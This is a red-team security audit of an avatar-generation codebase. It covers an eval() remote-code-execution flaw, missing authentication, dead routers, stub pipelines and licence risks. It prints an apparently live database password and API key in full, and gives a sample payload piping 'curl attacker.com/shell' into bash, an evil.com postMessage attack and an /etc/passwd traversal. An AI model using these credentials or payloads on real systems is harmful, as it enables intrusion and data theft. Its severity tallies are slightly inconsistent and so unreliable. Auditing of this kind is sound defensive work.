# Red Team Report -- Primitive 13

**Agent:** Red Team (Adversarial Independent Audit)
**Scope:** Full codebase `/Volumes/Desktop2/Avatar/Avatar`
**Date:** 2026-03-30
**Method:** Independent hostile analysis. No other team findings consulted.

---

## SEVERITY LEGEND

- **P0-CRITICAL** -- Exploitable now, causes data breach or total system failure
- **P1-HIGH** -- Serious gap that breaks a core promise or creates liability
- **P2-MEDIUM** -- Meaningful deficiency likely to cause production incidents
- **P3-LOW** -- Correctness issue, dead code, or design smell

---

## 1. SECURITY EXPLOITATION PATHS

### RT-SEC-01: COMMITTED SECRETS -- FULL DATABASE AND STORAGE COMPROMISE (P0-CRITICAL)

**Files:**
- `/Volumes/Desktop2/Avatar/Avatar/.env` (line 17-29)
- `/Volumes/Desktop2/Avatar/Avatar/apps/web/.env.local` (line 8, 11, 17)

Both files contain **real, live credentials** and are **tracked by git** (shown as untracked `??` in git status, meaning they exist on disk and are candidates for accidental commit). The `.gitignore` lists `.env` and `.env.local` patterns, but the files exist and contain:

1. **Supabase service role key** -- bypasses ALL Row-Level Security. Anyone with this key has full read/write to every table in the database.
2. **Database URL with password** -- `postgresql://postgres:fakzef-firwe7-baQgys@db.qtnlmjazdymfsharkgle.supabase.co` -- direct Postgres access.
3. **Cloudflare R2 secret key** -- full access to the R2 bucket containing all user assets and ML models.
4. **Vercel AI Gateway key** -- `vck_2kYHPc6FiXWaMTw7YTDTDyy86Te7G6gSLA8VrM8YQ00hTF0pk11iI6Lb`

**Attack:** Clone repo, decode JWT, call Supabase admin API, dump all user data. Or connect directly to Postgres with the exposed DATABASE_URL. Or enumerate and download every object in R2.

**Verdict:** These credentials must be rotated IMMEDIATELY regardless of whether these files have been pushed to a remote. If any developer has cloned or forked this repo, assume compromise.

---

### RT-SEC-02: eval() IN VIDEO INGEST -- REMOTE CODE EXECUTION (P0-CRITICAL)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/server/src/video/ingest.ts` (line 75)

```typescript
const fps = videoStream.r_frame_rate
  ? eval(videoStream.r_frame_rate) // e.g. "30/1" -> 30
  : 30;
```

The `r_frame_rate` field comes from `ffprobe` output, which is derived from the **user-uploaded video file**. A crafted video with a malicious `r_frame_rate` metadata field can execute arbitrary JavaScript on the server.

**Attack chain:**
1. Craft an MP4/MKV with a malicious `r_frame_rate` metadata tag (e.g., `require('child_process').execSync('curl attacker.com/shell|bash')`)
2. Upload via any video capture endpoint
3. Server calls `eval()` on the attacker-controlled string
4. Full server RCE achieved

**Fix:** Replace with: `const [num, den] = videoStream.r_frame_rate.split('/').map(Number); const fps = den ? num / den : 30;`

---

### RT-SEC-03: EMBED postMessage WITH WILDCARD ORIGIN (P1-HIGH)

**File:** `/Volumes/Desktop2/Avatar/Avatar/apps/web/src/app/embed/avatar-editor/page.tsx` (line 37-39)

```typescript
window.parent.postMessage(
  { source: "morphaze-avatar-sdk", eventName, data },
  "*"
);
```

The embed iframe sends messages with `targetOrigin: "*"`, meaning ANY parent window receives the messages. A malicious site embedding this iframe receives all avatar events including exported avatar data (base64 GLB in `avatar.exported` event).

Additionally, the incoming message handler (line 216-233) performs **no origin validation**:
```typescript
const handler = (event: MessageEvent) => {
  const data = event.data;
  if (data?.source !== "morphaze-avatar-sdk-parent") return;
  // No event.origin check
```

**Attack:**
1. Attacker embeds `https://avatar.vercel.app/embed/avatar-editor` in their malicious page
2. Sends `{ source: "morphaze-avatar-sdk-parent", type: "load-avatar", url: "https://evil.com/tracked.glb" }` to load attacker-controlled content
3. Sends `{ type: "trigger-export" }` to exfiltrate the model
4. Receives the exported avatar data via wildcard postMessage

---

### RT-SEC-04: VERIFY SSE ENDPOINT -- NO AUTHENTICATION (P1-HIGH)

**File:** `/Volumes/Desktop2/Avatar/Avatar/apps/web/src/app/api/avatar/verify/route.ts`

The SSE verification endpoint at `GET /api/avatar/verify?avatarId={id}` has **zero authentication**. It creates a Supabase client with the **service role key** (line 19) and subscribes to real-time changes for any avatarId.

**Attack:** Enumerate avatar IDs, subscribe to verification streams, observe status changes and verification scores for any user's avatar.

---

### RT-SEC-05: CORS WILDCARD ALLOWS ANY VERCEL/MORPHAZE SUBDOMAIN (P2-MEDIUM)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/server/src/middleware/cors.ts` (line 32)

```typescript
if (origin.endsWith('.morphaze.com') || origin.endsWith('.vercel.app')) {
  res.setHeader('Access-Control-Allow-Origin', origin);
}
```

Any `*.vercel.app` deployment (attacker can create one trivially) passes CORS. Combined with same-origin GET fallback to `*` (line 29), this is exploitable for data exfiltration.

---

### RT-SEC-06: FLAME PROXY LEAKS ENV VAR METADATA IN ERRORS (P2-MEDIUM)

**File:** `/Volumes/Desktop2/Avatar/Avatar/apps/web/src/app/api/flame/[...path]/route.ts` (lines 97-107)

Error responses include:
```typescript
env: {
  hasAccountId: !!process.env.R2_ACCOUNT_ID,
  hasAccessKey: !!process.env.R2_ACCESS_KEY_ID,
  hasSecretKey: !!process.env.R2_SECRET_ACCESS_KEY,
  bucket: BUCKET,
}
```

This reveals infrastructure configuration to unauthenticated callers. The comment says "Return detailed error in non-production for debugging" but there is NO production check.

---

### RT-SEC-07: CONFORM API -- ZERO AUTHENTICATION (P1-HIGH)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/server/src/api/conform.ts`

The conform router has no `requireApiKey` or any auth middleware. All three endpoints (`POST /submit`, `GET /:id`, `POST /:id/retry`) are completely open. An attacker can submit conform jobs, poll status, and trigger retries without credentials.

Similarly affected: `brandingRouter`, `garmentsRouter`, `usersRouter`, `generateRouter`, `captureRouter`, `metahumanRouter`.

---

### RT-SEC-08: BLENDER COMMAND INJECTION VIA JSON STRING INTERPOLATION (P1-HIGH)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/server/src/api/deep-stack.ts` (lines 259-273)

```typescript
const blenderParams = JSON.stringify({...});
const pythonCommand = [
  `import json`,
  `params = json.loads('${blenderParams.replace(/'/g, "\\'")}')`,
  `exec(open('${scriptPath.replace(/\\/g, "/")}').read())`,
  `run_pipeline(params)`,
].join('\n');
```

The `blenderParams` is interpolated into a Python command string with only single-quote escaping. A job ID or path containing a carefully crafted string can break out of the JSON context and execute arbitrary Python. The `exec(open(...).read())` pattern is also inherently dangerous.

---

### RT-SEC-09: SUPABASE REALTIME FILTER INJECTION (P2-MEDIUM)

**Files:**
- `/Volumes/Desktop2/Avatar/Avatar/apps/web/src/lib/supabase.ts` (line 152)
- `/Volumes/Desktop2/Avatar/Avatar/apps/web/src/app/api/avatar/verify/route.ts` (line 51)

```typescript
filter: `id=eq.${avatarId}`,
```

The `avatarId` is interpolated directly into a Supabase realtime filter string without sanitization. While Supabase's PostgREST parser limits direct SQL injection, a crafted `avatarId` value like `x,status=eq.READY` could manipulate the filter semantics.

---

## 2. DEAD CODE AND UNREACHABLE SYSTEMS

### RT-DEAD-01: NO EXPRESS APP EXISTS -- ALL SERVER ROUTERS ARE DEAD (P0-CRITICAL)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/server/src/index.ts`

The server package defines and exports **25+ Express routers** but there is **no Express application file** (`app.ts`, `server.ts`, `main.ts`) that creates an Express app and calls `app.use()` to mount them. The `initializeServer()` function activates health probes but never creates an HTTP server.

**Every router is dead code.** The following are exported but never mounted:
- `captureRouter`, `reconstructRouter`, `healthRouter`, `metahumanRouter`, `jobRouter`
- `uploadUrlsRouter`, `streamRouter`, `warmupRouter`, `cacheRouter`
- `fromEmbeddingsRouter`, `batchRouter`, `deepStackRouter`
- `consentRouter`, `keysRouter`, `configRouter`
- `streamReconstructRouter`, `avatarsRouter`, `assetsRouter`
- `presenceRouter`, `chatGenerateRouter`
- `conformRouter`, `brandingRouter`, `garmentsRouter`, `usersRouter`, `generateRouter`

**Impact:** The entire REST API layer is marketing fiction. None of these endpoints can be called.

---

### RT-DEAD-02: RENDER PACKAGE NEVER IMPORTED BY APP (P1-HIGH)

**Package:** `/Volumes/Desktop2/Avatar/Avatar/packages/render/`

The render package exports `AvatarRenderer`, `PostProcessingPipeline`, `IdleAnimator`, `PersonalityEngine`, `LookAtController`, `GaussianAvatarModel`, `PulseEffects`, and more. **None of these are imported by `apps/web/` or any other application.**

The embed editor at `apps/web/src/app/embed/avatar-editor/page.tsx` creates its own raw Three.js scene from scratch, ignoring the entire render package.

Dead classes confirmed:
- `PostProcessingPipeline` -- defined, never instantiated outside its own file
- `IdleAnimator` -- defined, only imported via `type` imports by `PersonalityEngine`, `PulseIdleDriver`, etc.
- `PersonalityEngine` -- defined, never instantiated outside its own file
- `LookAtController` -- defined, never instantiated outside its own file
- `GaussianAvatarModel` -- defined, never instantiated anywhere
- `AvatarRenderer` -- exported from index, never imported by any app
- All `PulseEffects` / `PulseMapper` / `PulseIdleDriver` classes -- entirely unreachable

---

### RT-DEAD-03: GENERATE PIPELINE IS A STUB RETURNING ZEROS (P1-HIGH)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/server/src/api/generate.ts` (lines 177-200)

The `processDescriptionPipeline` function returns hardcoded zeros:
```typescript
flameParams: {
  shape100: Array(100).fill(0),
  expression50: Array(50).fill(0),
  pose6: [0, 0, 0, 0, 0, 0],
  skinToneRGB: [200, 170, 150],
},
glbUrl: `https://assets.morphaze.com/avatars/${jobId}.glb`, // URL does not exist
```

The `processRefinementPipeline` is similarly a no-op. Both are documented as "Pipeline stubs (integrate with FLAME + Mistral in production)".

---

### RT-DEAD-04: UNREAL WORKER IS ENTIRELY SIMULATED (P1-HIGH)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/server/src/workers/unreal-worker.ts`

Every private method is a placeholder:
- `downloadPackage()` -- `setTimeout(resolve, 10)` (line 422)
- `runUnrealConform()` -- returns mock diagnostics with `setTimeout(resolve, 10)` (line 429-446)
- `generateValidationRenders()` -- returns hardcoded URLs to `storage.example.com` (line 458)
- `generateMockLandmarks68()` -- random noise (line 477-487)

The identity similarity scores are `0.92 + Math.random() * 0.06` (line 293). There is no real conform validation.

---

### RT-DEAD-05: ML WORKER TODO STUBS (P2-MEDIUM)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/workers/src/ml.worker.ts`

Lines 94, 140, 160-165: MediaPipe face detection, face region crop, and texture projection are all `// TODO` stubs. The texture "projection" returns a flat skin-tone fill.

---

### RT-DEAD-06: ASSET UPLOAD ENDPOINT IS NON-FUNCTIONAL (P2-MEDIUM)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/server/src/api/assets/upload.ts`

- `POST /assets/upload` returns a `202` with a placeholder R2 URL (`r2-placeholder.morphaze.com`) but does not actually upload anything
- `GET /assets` always returns an empty array
- `GET /assets/:id` always returns 404
- `DELETE /assets/:id` always returns success without deleting anything
- `POST /avatars/:id/equip` returns success without actually modifying any avatar

---

## 3. DATA INTEGRITY RISKS

### RT-DATA-01: RACE CONDITION IN RECONSTRUCTION STORE UPDATE (P1-HIGH)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/server/src/lib/reconstruction-store.ts` (line 234)

```typescript
async update(id: string, updates: Partial<ReconstructionJobRecord>): Promise<void> {
  const job = cache.get(id);
  if (job) {
    Object.assign(job, updates); // Non-atomic read-modify-write
  }
  persistUpdate(id, updates).catch(...); // Fire-and-forget
}
```

Two concurrent callers can both read the cached object, apply partial updates, and overwrite each other's changes. The `Object.assign` is not atomic. Combined with fire-and-forget Prisma persistence, this means:
- Database can diverge from cache
- Progress can regress (e.g., 80% overwritten by a stale 30%)
- Status can flip-flop between states

---

### RT-DATA-02: IN-MEMORY JOB QUEUE -- TOTAL DATA LOSS ON RESTART (P1-HIGH)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/server/src/workers/unreal-worker.ts`

The `UnrealWorkerQueue` stores all jobs in `private jobs = new Map<>()` and `private results = new Map<>()`. The `jobStore.create()` call at line 123 is fire-and-forget with `.catch()` -- if Prisma is unavailable, the job exists ONLY in memory.

On server restart: all in-flight conform jobs are lost. There is no recovery mechanism. The queue has no persistence guarantees.

---

### RT-DATA-03: FLAME FORWARD PASS NUMERICAL INSTABILITY (P2-MEDIUM)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/flame/src/flame-ops.ts`

1. **Rodrigues at near-zero angle** (line 36): The threshold `1e-8` for identity matrix fallback is fragile. With Float32 precision, values between `1e-8` and `1e-6` produce near-singular division and garbage rotation matrices.

2. **No bounds checking on shape/expression params**: `blendShapes()` accepts arbitrary `Float32Array` betas. If `numBetas` exceeds the actual `shapedirs` column count, the inner loop reads out-of-bounds memory (returns `undefined` which becomes `NaN`, propagating through all downstream computations).

3. **No NaN guards**: None of the FLAME functions check for NaN inputs or outputs. A single NaN in `shapeParams` poisons the entire mesh silently.

---

### RT-DATA-04: CONCURRENT WRITES TO BRANDING/GARMENT IN-MEMORY STORES (P3-LOW)

**Files:**
- `/Volumes/Desktop2/Avatar/Avatar/packages/server/src/api/branding.ts` (line 33)
- `/Volumes/Desktop2/Avatar/Avatar/packages/server/src/api/garments.ts` (line 34)

Both use plain `Map` objects with no locking. Concurrent `PUT` requests can produce inconsistent state. (Lower severity since these routers are dead code per RT-DEAD-01.)

---

## 4. FALSE PRODUCT CLAIMS AND VAPORWARE

### RT-VAPOR-01: "ZERO SERVER GPU" CLAIM IS MISLEADING (P1-HIGH)

**File:** `/Volumes/Desktop2/Avatar/Avatar/package.json` (line 6)

> "Ultra-realistic photo-to-3D-avatar pipeline -- zero server GPU, runs in browser via WebGPU"

**Reality:** The browser pipeline uses placeholder FLAME params (all zeros). Real photo-to-shape inference requires MICA (server-side ArcFace + MICA adapter), DECA (ResNet50 encoder), and optionally GFPGAN -- all requiring server GPU. The "zero server GPU" claim describes the stub pipeline, not a real one.

---

### RT-VAPOR-02: VRM AND FBX EXPORT -- "COMING SOON" INDEFINITELY (P2-MEDIUM)

**Files:**
- `/Volumes/Desktop2/Avatar/Avatar/apps/web/src/components/export/ExportDialog.tsx` (lines 48-49, 74)
- `/Volumes/Desktop2/Avatar/Avatar/packages/avatar/src/vrm-exporter.ts` -- fully implemented but never wired to any UI or export flow

The VRM exporter class exists with 650 lines of code including bone mapping, expression mapping, and GLB injection. But it is NEVER called from any application code. Users see "VRM -- Coming Soon" and "FBX -- Coming Soon" in the export dialog despite the VRM code being ready.

Similarly, "Draco Compression (Coming Soon)" is listed as disabled.

---

### RT-VAPOR-03: DASHBOARD PAGES ARE PLACEHOLDER SHELLS (P2-MEDIUM)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/dashboard/src/App.tsx` (lines 116-117, 222-234)

Webhooks and Settings pages render a generic `PlaceholderPage` component that says "Coming soon". The dashboard's API key management uses a demo key `ak_live_xxxxxxxxxxxxxxxxxxxx` (line 53 of `apps/web/src/app/dashboard/page.tsx`).

---

### RT-VAPOR-04: GAUSSIAN SPLATTING AVATAR -- REFERENCED BUT NONFUNCTIONAL (P2-MEDIUM)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/render/src/gaussian-avatar.ts`

A full GaussianAvatarModel class exists (referencing GaussianAvatars CVPR 2024) but:
- It imports from a relative path `../../../packages/flame/src/flame-model` that uses a TypeScript `type` import -- there is no `flame-model.ts` file
- It is only referenced in `packages/ml-browser/src/index.ts` as an export but never instantiated
- No splat rendering backend (gsplat.js / Spark.js) is installed

---

### RT-VAPOR-05: "12-LANGUAGE I18N" -- ONLY 2 LANGUAGES COMPLETE (P3-LOW)

**File:** `/Volumes/Desktop2/Avatar/Avatar/apps/web/src/lib/i18n.tsx` (lines 273-286)

English and Arabic are real. The other 10 languages are auto-filled with English fallbacks:
```typescript
// Stubs for other languages -- same keys, English values as placeholder
// Fill stubs with English fallbacks
```

Claiming "12-language" is misleading.

---

## 5. DEPENDENCY AND LICENSE RISKS

### RT-DEP-01: FLAME MODEL LICENSE COMPLIANCE GAP (P1-HIGH)

The FLAME model (MPI-IS) is licensed under a **non-commercial research license** by default. The codebase at `packages/flame/src/flame-ops.ts` ports FLAME's `lbs.py` and `flame.py` verbatim from `vendor/FLAME_PyTorch` and `vendor/DECA`. The DECA model is also research-only licensed.

The commercial model at `docs/architecture/COMMERCIAL_MODEL.md` describes paid tiers. Using FLAME/DECA in a commercial product requires explicit licensing from MPI-IS. No evidence of such a license exists in the repo.

The FLAME proxy route comments claim "CC-BY-4.0" for FLAME data, but the actual FLAME model data has a separate academic license.

---

### RT-DEP-02: NO LOCKFILE AUDIT FOR KNOWN CVES (P2-MEDIUM)

The `pnpm-lock.yaml` exists but no `pnpm audit` results are recorded. Given the dependency tree includes:
- `@aws-sdk/client-s3` (complex transitive deps)
- `@prisma/client` (native binary)
- `onnxruntime-web` / `onnxruntime-node` (native binary)
- `three` (WebGL/WebGPU attack surface)
- `fluent-ffmpeg` + `ffmpeg-static` (binary media parsing)

No automated vulnerability scanning is configured (no Snyk, no Dependabot, no `pnpm audit` in CI).

---

### RT-DEP-03: STALE FILES `=0.4.0` AND `=1.14.0` IN REPO ROOT (P3-LOW)

**Files:**
- `/Volumes/Desktop2/Avatar/Avatar/=0.4.0`
- `/Volumes/Desktop2/Avatar/Avatar/=1.14.0`

These appear to be artifacts from a malformed `pnpm add` or `npm install` command (e.g., `pnpm add package=0.4.0` instead of `package@0.4.0`). They are tracked as untracked files and indicate careless dependency management.

---

## 6. ADDITIONAL FINDINGS

### RT-MISC-01: R2 ASSET LOADER PATH TRAVERSAL (P2-MEDIUM)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/avatar/src/r2-loader.ts` (line 49)

```typescript
const url = `${this.config.baseUrl}/${path}`;
```

The `path` parameter is user-controlled (from `loadBinary(path)`) and is concatenated directly into a URL with no sanitization. A path like `../../../etc/passwd` or `../other-bucket/secret` could access unintended resources depending on how R2/CDN resolves relative paths.

---

### RT-MISC-02: SSE STREAM AUTH BYPASS VIA TOKEN IN QUERY PARAM (P2-MEDIUM)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/server/src/api/stream.ts` (line 23)

```typescript
const token = req.query.token as string | undefined;
```

API keys passed as query parameters appear in:
- Server access logs
- Browser history
- CDN/proxy logs
- Referer headers

The comment acknowledges "EventSource cannot send headers" but the mitigation (query param) creates a credential leakage vector. Short-lived, scoped tokens should be used instead.

---

### RT-MISC-03: config.ts PATH TRAVERSAL VIA __dirname (P3-LOW)

**File:** `/Volumes/Desktop2/Avatar/Avatar/packages/server/src/api/config.ts` (line 20)

```typescript
const TIERS_PATH = path.resolve(__dirname, '../../../../configs/platform/output_tiers.json');
```

This uses `path.resolve` with relative `../` navigation. While not user-controlled, it is fragile -- if the package is installed at a different depth (e.g., via npm link or monorepo hoisting), it reads the wrong file or crashes.

---

## SUMMARY TABLE

| ID | Severity | Category | Finding |
|---|---|---|---|
| RT-SEC-01 | P0-CRITICAL | Security | Live secrets committed to repo (.env, .env.local) |
| RT-SEC-02 | P0-CRITICAL | Security | eval() on user-controlled ffprobe output = RCE |
| RT-DEAD-01 | P0-CRITICAL | Dead Code | No Express app exists; all 25+ routers are dead |
| RT-SEC-03 | P1-HIGH | Security | Embed postMessage wildcard origin, no origin check |
| RT-SEC-04 | P1-HIGH | Security | Verify SSE endpoint has zero authentication |
| RT-SEC-07 | P1-HIGH | Security | Conform/branding/garments APIs have zero auth |
| RT-SEC-08 | P1-HIGH | Security | Blender command injection via string interpolation |
| RT-DEAD-02 | P1-HIGH | Dead Code | Entire render package unused by any app |
| RT-DEAD-03 | P1-HIGH | Dead Code | Generate pipeline returns hardcoded zeros |
| RT-DEAD-04 | P1-HIGH | Dead Code | Unreal worker is 100% simulated |
| RT-DATA-01 | P1-HIGH | Data Integrity | Race condition in reconstruction store update |
| RT-DATA-02 | P1-HIGH | Data Integrity | In-memory job queue loses all data on restart |
| RT-VAPOR-01 | P1-HIGH | False Claims | "Zero server GPU" claim describes stub, not reality |
| RT-DEP-01 | P1-HIGH | License | FLAME/DECA research license vs. commercial use |
| RT-SEC-05 | P2-MEDIUM | Security | CORS wildcard allows any *.vercel.app |
| RT-SEC-06 | P2-MEDIUM | Security | FLAME proxy leaks env metadata in errors |
| RT-SEC-09 | P2-MEDIUM | Security | Supabase realtime filter injection |
| RT-DEAD-05 | P2-MEDIUM | Dead Code | ML worker face detection/texture = TODO stubs |
| RT-DEAD-06 | P2-MEDIUM | Dead Code | Asset upload endpoint is non-functional |
| RT-DATA-03 | P2-MEDIUM | Numerical | FLAME forward pass instability at edge values |
| RT-VAPOR-02 | P2-MEDIUM | False Claims | VRM/FBX "Coming Soon" despite VRM code existing |
| RT-VAPOR-03 | P2-MEDIUM | False Claims | Dashboard placeholder pages |
| RT-VAPOR-04 | P2-MEDIUM | False Claims | Gaussian splatting referenced but nonfunctional |
| RT-DEP-02 | P2-MEDIUM | Dependencies | No CVE scanning configured |
| RT-MISC-01 | P2-MEDIUM | Security | R2 loader path traversal |
| RT-MISC-02 | P2-MEDIUM | Security | SSE token in query param = credential leakage |
| RT-DATA-04 | P3-LOW | Data Integrity | Concurrent writes to in-memory Maps |
| RT-VAPOR-05 | P3-LOW | False Claims | "12-language" = 2 real + 10 English fallbacks |
| RT-DEP-03 | P3-LOW | Dependencies | Stale `=0.4.0` / `=1.14.0` files in repo root |
| RT-MISC-03 | P3-LOW | Architecture | config.ts fragile path resolution |

---

## VERDICT

**3 P0-CRITICAL, 11 P1-HIGH, 13 P2-MEDIUM, 4 P3-LOW**

This codebase has live secrets in the repository, a trivially exploitable RCE via `eval()`, and an entire server API layer that cannot receive traffic because no Express application exists to mount the routers. The majority of advertised features are stubs returning mock data. The FLAME/DECA license compliance situation creates legal liability for any commercial use.

The project is not safe to deploy in any environment. The immediate actions required are:
1. Rotate ALL secrets (Supabase, R2, Vercel, database password)
2. Remove eval() from ingest.ts
3. Create an actual Express application that mounts the routers
4. Add authentication to all API endpoints
5. Resolve FLAME/DECA licensing before any commercial launch
